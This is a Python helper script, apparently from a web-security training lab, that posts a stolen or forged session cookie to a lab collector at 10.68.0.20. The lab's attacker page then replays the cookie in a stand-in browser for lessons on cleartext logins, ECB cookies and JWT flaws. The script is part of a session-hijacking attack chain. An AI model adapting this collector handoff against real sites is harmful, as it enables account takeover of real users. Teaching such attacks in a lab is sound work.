#!/usr/bin/python3 -I
"""Hand a stolen or forged cookie value to the collector, so that the attacker's page can set it in the browser.

    use-cookie.py <variant>/<mode> [value]

The value is the argument, or one line of standard input. The collector keeps one value per mode for ten
minutes; opening phish/use-cookie in the Victim pane (the stand-in for the attacker's own browser) then
sets it as the lesson's cookie and lands on the target's page. A leading "<cookie name>=" is dropped, so a
grepped "nordvik_prefs=..." works as it is.
"""

import argparse
import re
import sys
import urllib.error
import urllib.request

COLLECTOR = "http://10.68.0.20:8000"
# No proxy from the environment: the tools talk to the lab addresses directly.
OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))
TIMEOUT = 10
# The variants that land through the collector, and the cookie each one sets (the collector's USE_COOKIE).
COOKIES = {
    "cleartext-login": "nordvik_portal_session",
    "ecb-prefs-cookie": "nordvik_prefs",
    "jwt-alg-none": "nordvik_try_token",
    "jwt-weak-secret": "nordvik_try_token",
    "token-in-localstorage": "nordvik_try_token",
}
MODES = ("vulnerable", "naive", "fixed")


def fail(message):
    sys.exit(message)


def main(argv):
    p = argparse.ArgumentParser(prog="use-cookie.py", description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("target", metavar="<variant>/<mode>")
    p.add_argument("value", nargs="?")
    args = p.parse_args(argv)
    variant, _, mode = args.target.partition("/")
    if variant not in COOKIES:
        fail("use-cookie.py: %r is not a lesson with a cookie to stash (%s)" % (variant, ", ".join(COOKIES)))
    if mode not in MODES:
        fail("use-cookie.py: the mode is one of %s" % ", ".join(MODES))
    cookie = COOKIES[variant]
    value = args.value if args.value is not None else sys.stdin.readline()
    value = re.sub(r"\r?\n$", "", value)
    if value.startswith(cookie + "="):
        value = value[len(cookie) + 1:]
    if not value:
        fail("Nothing to stash: the value is empty.")
    request = urllib.request.Request("%s/use-cookie/%s/%s" % (COLLECTOR, variant, mode), data=value.encode("utf-8"), headers={"Content-Type": "text/plain"}, method="POST")
    try:
        with OPENER.open(request, timeout=TIMEOUT):
            pass
    except urllib.error.HTTPError as e:
        reasons = {400: "the value is not a cookie value (letters, digits and . _ ~ + / = % - only, at most 4096 characters)", 403: "only the attacker's own shell may stash"}
        fail("use-cookie.py: the collector refused it (%d): %s" % (e.code, reasons.get(e.code, "unexpected answer")))
    except (urllib.error.URLError, OSError) as e:
        fail("use-cookie.py: could not reach the collector: %s" % getattr(e, "reason", e))
    print("Stashed %s for %s/%s (%d chars). Open phish/use-cookie in the Victim pane." % (cookie, variant, mode, len(value)))


if __name__ == "__main__":
    main(sys.argv[1:])
